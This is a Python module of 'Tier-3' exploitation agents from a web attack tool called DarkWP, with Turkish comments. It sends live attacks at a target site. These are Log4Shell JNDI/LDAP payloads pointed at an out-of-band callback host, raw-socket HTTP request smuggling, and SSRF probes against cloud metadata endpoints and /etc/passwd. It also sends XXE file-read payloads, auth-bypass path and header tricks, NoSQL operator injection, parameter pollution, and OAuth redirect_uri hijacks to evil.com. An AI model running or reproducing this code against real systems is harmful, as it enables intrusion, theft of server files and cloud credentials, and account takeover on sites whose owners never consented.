# agents/tier3.py — DarkWP Tier-3 (ileri somuru) eklentileri
import sys, re, json, time, socket, ssl, base64
from urllib.parse import urlparse, urljoin, urlsplit, urlunsplit

dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

def _root(bus):
    return getattr(bus, "root", None) or (urlparse(bus.target).scheme + "://" + bus.host)
def _abs(bus, path):
    return urljoin(_root(bus) + "/", str(path).lstrip("/"))

class Log4ShellAgent(Agent):
    name = "Log4ShellAgent"
    def discover(self, bus, http):
        try:
            if not bus.oob or not bus.oob.base: return
            if bus.oob.base.startswith("http://") and not getattr(bus.oob, "_domain", None):
                bus.log("  [log4shell] local HTTP OOB ile LDAP callback alinamaz -> atlandi (--interactsh gerekli)")
                return
        except Exception: return
        tok = bus.oob.token(); u = bus.oob.url(tok)
        if not u: return
        host = u.replace("http://","").replace("https://","").split("/")[0]
        pl = "${jndi:ldap://%s/%s}" % (host, tok)
        try:
            bus.data["oob_pending"].append({"token":tok,"type":"log4j","url":bus.target,
                                            "how":"Log4Shell OOB","label":"Log4Shell (OOB)"})
            http.request(bus.target, headers={"User-Agent":pl,"X-Forwarded-For":pl,"Referer":pl}, allow_redirects=False)
            for p in bus.points[:5]:
                for param in list((p.get("data") or {}).keys())[:1]:
                    dw.inject(http, p, param, pl, allow_redirects=False)
        except Exception:
            pass

class SmugglingAgent(Agent):
    name = "SmugglingAgent"
    def followup(self, bus, http):
        try:
            port = 443 if bus.target.startswith("https") else 80
            s = socket.create_connection((bus.domain, port), timeout=6)
            if port == 443:
                ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=bus.domain)
            req = ("POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n"
                   "0\r\n\r\nGET / HTTP/1.1\r\nHost: %s\r\n\r\n" % (bus.host, bus.host)).encode()
            s.sendall(req); s.settimeout(3)
            data = b""
            try: data = s.recv(4096)
            except Exception: pass
            s.close()
            txt = (data or b"").decode("latin1", "ignore")
            if txt.count("HTTP/1.") >= 2:
                bus.add_finding("HTTP Request Smuggling (olasi TE.CL)","Medium",bus.target,"coklu yanit",
                    txt[:120], exploited=False, confidence="olası", how="raw socket CL+TE", category="Smuggling")
        except Exception:
            pass

class HPPAgent(Agent):
    name = "HPPAgent"
    def discover(self, bus, http):
        n = 0
        for p in bus.points[:8]:
            data = p.get("data") or {}
            if not data: continue
            key = list(data.keys())[0]
            base = http.request(p["url"], "GET", params=data) if p["method"].upper() == "GET" else http.request(p["url"], "POST", data=data)
            if not base: continue
            try:
                if p["method"].upper() == "GET":
                    r = http.request(p["url"], "GET", params=[(key, data[key]), (key, "x")])
                else:
                    r = http.request(p["url"], "POST", data=[(key, data[key]), (key, "x")])
            except Exception:
                continue
            if r and r.status_code == base.status_code and abs(len(r.text or "") - len(base.text or "")) > 25:
                bus.add_finding("HTTP Parameter Pollution (olasi)","Low",p["url"],"param=" + key,
                    "duplicate param yaniti degisti", exploited=False, confidence="olası",
                    how="%s=%s&%s=x" % (key, key), category="HPP")
                n += 1
                if n >= 3: return

class SSRFDeepAgent(Agent):
    name = "SSRFDeepAgent"
    HINTS = ("url","uri","link","src","dest","redirect","host","site","callback","feed","proxy","img","image","domain","api")
    TGTS = ["http://127.0.0.1:80/","http://0.0.0.0:80/","http://[::1]/","http://2130706433/",
            "http://0x7f000001/","http://127.1/","http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/","file:///etc/passwd"]
    def discover(self, bus, http):
        tested = 0
        for p in bus.points[:12]:
            for param in list((p.get("data") or {}).keys()):
                if not any(h in param.lower() for h in self.HINTS): continue
                tested += 1
                for tgt in self.TGTS:
                    r = dw.inject(http, p, param, tgt)
                    if not r: continue
                    low = (r.text or "")
                    if tgt.endswith("/etc/passwd") and "root:x:0:0:" in low:
                        bus.add_finding("SSRF file:// dosya okuma","High",p["url"],"param=" + param,"passwd sizdi",
                            exploited=True,confidence="kesin",how=bus.curl(p,param,tgt),category="SSRF"); return
                    if "ami-id" in low or "project-id" in low or "instance-id" in low:
                        bus.add_finding("SSRF metadata (deep)","High",p["url"],"param=" + param,"metadata sizdi",
                            exploited=True,confidence="kesin",how=bus.curl(p,param,tgt),category="SSRF"); return
                    if "localhost" in low and len(low) > 50:
                        bus.add_finding("SSRF ic yanit (deep)","Medium",p["url"],"param=" + param,"localhost yaniti",
                            exploited=False,confidence="olası",how=bus.curl(p,param,tgt),category="SSRF"); return
                if tested >= 8: return

class XXEDeepAgent(Agent):
    name = "XXEDeepAgent"
    PAYS = [
      '<?xml version="1.0"?><root><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/></root>',
      '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><r/>',
      '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>&xxe;</r>'
    ]
    def discover(self, bus, http):
        eps = [bus.target] + [p["url"] for p in bus.points if p["method"].upper() == "POST"][:4]
        for url in list(dict.fromkeys(eps))[:5]:
            for pay in self.PAYS:
                r = http.request(url, "POST", data=pay, headers={"Content-Type":"application/xml"})
                if not r: continue
                if "root:x:0:0:" in (r.text or ""):
                    bus.add_finding("XXE (deep) /etc/passwd","High",url,"XInclude/entity","passwd sizdi",
                        exploited=True,confidence="kesin",how="POST XML",category="XXE")
                    return
                if r.status_code == 500 and "xml" in (r.text or "").lower():
                    bus.add_finding("XXE izi (deep, olası)","Low",url,"xml 500","",
                        exploited=False,confidence="olası",how="POST XML",category="XXE")

class AuthBypassDeepAgent(Agent):
    name = "AuthBypassDeepAgent"
    def discover(self, bus, http):
        bases = ["/admin","/administrator","/manager","/dashboard","/panel","/console"]
        for p in bases:
            u = _abs(bus, p)
            b = http.request(u, allow_redirects=False)
            if not (b and b.status_code in (401, 403)): continue
            net = urlparse(u).netloc
            variants = [u + "/", u + ";", u + "/.", "//" + net + "/" + p.lstrip("/"), u + "%20", u + "?x=1"]
            for v in variants:
                r = http.request(v, allow_redirects=False)
                if r and r.status_code == 200:
                    bus.add_finding("Auth bypass (path trick)","High",v,"variant","403->200",
                        exploited=True,confidence="kesin",how="GET " + v,category="Auth"); return
            for m, h in [("POST",{}),("HEAD",{}),("GET",{"X-Forwarded-For":"127.0.0.1"}),
                         ("GET",{"X-Original-URL":"/"}),("GET",{"X-Rewrite-URL":"/"}),
                         ("GET",{"X-Forwarded-Host":"localhost"})]:
                r = http.request(u, m, headers=h, allow_redirects=False)
                if r and r.status_code == 200:
                    bus.add_finding("Auth bypass (method/header)","High",u,m + str(h),"403->200",
                        exploited=True,confidence="kesin",how=m + " " + u,category="Auth"); return

class AuthDiffAgent(Agent):
    name = "AuthDiffAgent"
    def followup(self, bus, http):
        if not bus.data.get("authenticated"): return
        n = 0
        for p in bus.points[:10]:
            url = p["url"]; data = p.get("data") or {}
            if not data: continue
            if p["method"].upper() == "GET":
                auth = http.request(url, "GET", params=data)
                try:
                    anon = http.request(url, "GET", params=data, anon=True, timeout=10)
                except Exception: continue
            else:
                auth = http.request(url, "POST", data=data)
                try:
                    anon = http.request(url, "POST", data=data, anon=True, timeout=10)
                except Exception: continue
            if auth is None or anon is None: continue
            at = auth.text or ""; an = anon.text or ""
            if auth.status_code == 200 and anon.status_code == 200 and len(at) > 100 and len(an) > 100:
                if dw.ratio(at, an) < 0.80 and "login" not in an.lower() and "signin" not in an.lower():
                    bus.add_finding("Auth/IDOR veri sizintisi (olasi)","Medium",url,"anonim ve oturumlu farkli icerik",
                        "anonim erisim", exploited=False, confidence="olası",
                        how="anon vs auth karsilastirma", category="IDOR")
                    n += 1
                    if n >= 3: return

class NoSQLDeepAgent(Agent):
    name = "NoSQLDeepAgent"
    def discover(self, bus, http):
        n = 0
        for p in bus.points[:12]:
            for param in list((p.get("data") or {}).keys()):
                if not any(h in param.lower() for h in ("user","pass","email","id","name","search","query","filter")): continue
                try:
                    if p["method"].upper() == "GET":
                        _b = dict(p.get("data") or {}); _b[param + "[$ne]"] = "x"
                        r = http.request(p["url"], "GET", params=_b)
                    else:
                        dd = dict(p["data"]); dd[param + "[$ne]"] = "x"
                        r = http.request(p["url"], "POST", data=dd)
                except Exception:
                    continue
                base = http.request(p["url"], "GET", params=p["data"]) if p["method"].upper() == "GET" else http.request(p["url"], "POST", data=p["data"])
                if r and base and r.status_code == 200 and dw.ratio(base.text or "", r.text or "") < 0.85:
                    bus.add_finding("NoSQL Injection (derin, olası)","Medium",p["url"],"param=" + param,
                        "operator yaniti degisti", exploited=False, confidence="olası",
                        how=param + "[$ne]=x", category="NoSQL")
                    n += 1
                    if n >= 3: return

class OAuthDeepAgent(Agent):
    name = "OAuthDeepAgent"
    def discover(self, bus, http):
        seen = set()
        for l in [bus.target] + list(bus.links)[:150]:
            sp = urlparse(l)
            if sp.netloc != bus.host: continue
            q = dict(dw.parse_qsl(sp.query, keep_blank_values=True))
            if "redirect_uri" in q and l not in seen:
                seen.add(l)
                bus.add_candidate({"type":"oauthdeep","url":l.split("?")[0],"params":q,"score":6})
    def exploit(self, cand, bus, http):
        url = cand["url"]; params = dict(cand.get("params") or {})
        if "redirect_uri" not in params: return False
        orig = params.get("redirect_uri", "")
        ev = urlparse(orig).netloc or "legit"
        sch = urlparse(orig).scheme or "https"
        pays = ["https://evil.com","//evil.com","%2f%2fevil.com", sch + "://evil.com@" + ev,
                sch + "://" + ev + ".evil.com", sch + "://" + ev + "@evil.com"]
        for pl in pays:
            p2 = dict(params); p2["redirect_uri"] = pl
            r = http.request(url, "GET", params=p2, allow_redirects=False)
            loc = (r.headers.get("location","") if r else "")
            if r and 300 <= r.status_code < 400 and "evil.com" in loc:
                bus.add_finding("OAuth redirect_uri bypass (derin)","Medium",url,"payload=" + pl,
                    "Location: " + loc, exploited=True, confidence="kesin",
                    how="redirect_uri=" + pl, category="OAuth")
                return True
        return False
